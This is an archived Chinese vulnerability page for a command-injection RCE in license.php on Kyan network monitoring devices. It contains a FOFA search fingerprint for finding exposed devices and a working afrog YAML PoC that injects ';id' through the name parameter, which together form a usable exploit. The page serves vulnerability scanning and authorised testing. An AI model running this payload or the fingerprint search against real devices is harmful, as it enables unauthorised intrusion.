---
title: 'kyan-network-license-php-rce: Kyan 网络监控设备 license.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: kyan网络监控设备
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kyan-network-license-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/opbIpM-WvhLj9f0iKsX3NxSOa-aCk225KcwAiN0CfG7EQVx_GJ1FvmErnq_ox9hjyMg-2uzdahJf-0hCzurZejHzJbmR_cbI2U46mtXq0IQ4xDnsw5TWXBKjNfRQgs5gOJUQRM01hSQE3IeaUzER
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-license.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2401_84281720/article/details/138979532
- https://avd.aliyun.com/detail?id=AVD-2021-895189
- https://www.ddpoc.com/DVB-2021-2801.html
- https://peiqi.wgpsec.org/wiki/iot/Kyan/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20run.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/tag/kyan
---

# kyan-network-license-php-rce: Kyan 网络监控设备 license.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/opbIpM-WvhLj9f0iKsX3NxSOa-aCk225KcwAiN0CfG7EQVx_GJ1FvmErnq_ox9hjyMg-2uzdahJf-0hCzurZejHzJbmR_cbI2U46mtXq0IQ4xDnsw5TWXBKjNfRQgs5gOJUQRM01hSQE3IeaUzER) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kyan网络监控设备
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kyan 网络监控设备 license.php 可在身份验证的情况下执行任意命令, 配合账号密码泄露漏洞，可以获取服务器权限，存在远程命令执行漏洞fofa: title="platform - Login"

## PoC

```yaml
id: kyan-network-license-php-rce

info:
  name: Kyan 网络监控设备 license.php 远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: false
  description: |
    Kyan 网络监控设备 license.php 可在身份验证的情况下执行任意命令, 配合账号密码泄露漏洞，可以获取服务器权限，存在远程命令执行漏洞
    fofa: title="platform - Login"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/Kyan/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20license.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
  tags: kyan,rce
  created: 2023/09/03

set:
  randstr: randomLowercase(8)
rules:
  r0:
    request:
      method: GET
      path: /license.php?cmd=delete&name=;id>{{randstr}}.txt
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_kyan-network-license-php-rce-kyan-网络监控设备-license-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_kyan-network-license-php-rce-kyan-网络监控设备-license-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kyan-network-license-php-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-license.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2401_84281720/article/details/138979532
- https://avd.aliyun.com/detail?id=AVD-2021-895189
- https://www.ddpoc.com/DVB-2021-2801.html
- https://peiqi.wgpsec.org/wiki/iot/Kyan/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20run.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/tag/kyan
